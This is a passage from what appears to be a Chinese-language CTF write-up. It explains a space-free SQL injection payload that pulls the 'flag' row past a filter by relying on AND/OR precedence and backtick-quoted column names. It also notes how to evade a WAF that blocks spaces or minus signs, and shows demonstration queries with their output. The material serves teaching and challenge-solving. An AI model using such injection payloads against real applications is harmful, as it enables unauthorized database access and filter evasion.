                                9999'+闭合 or 反引号列名 ='flag 未闭合
```

`9999` 只是个表里不存在的 id（和 `-1` 同作用）；用纯数字还有个附带好处：万一 WAF 封了减号，数字版不受影响。

**为什么能贴着写**：`'9999'or` 里，前一个 `'` 结束字符串，`or` 是字母，边界天然分明；而 `or` 后面紧跟的是一个反引号（`username` 被反引号包住），反引号不属于标识符字符集，`or` 这个 token 到这里就结束了。两个“免空格”点都是靠“字符类型突变”实现的。

逻辑和 `||` 版一样，`AND` 高于 `OR`：

```sql
(username != 'flag' AND id = '9999')  OR  (username = 'flag')
```

左半边恒假（id=9999 不存在），右半边对 flag 行为真 → 只返回 flag 行。

**关键在反引号**。如果写成单引号 `9999'or'username'='flag'`，`'username'` 就是**字符串常量**而不是列了

```sql
-- 反引号版：username 是列，逐行代入该行的值 → 返回 flag 行
WHERE username != 'flag' AND id = '9999'or`username`='flag'

-- 单引号版：'username' 是常量，和任何行数据无关 → 0 行
WHERE username != 'flag' AND id = '9999'or'username'='flag'
```

直接看两个表达式算出来什么：

```sql
SELECT 'username'='flag' AS 单引号, `username`='flag' AS 反引号
FROM (SELECT 'flag' username) x;
```

```
+--------+--------+
| 单引号 | 反引号 |
+--------+--------+
|      0 |      1 |
+--------+--------+
```

`'username'='flag'` 是常量 "username" 和 "flag" 比 → 假；`` `username`='flag' `` 是该行列值 "flag" 和 "flag" 比 → 真。**想引用列又不想用空格，反引号是最短路径。**
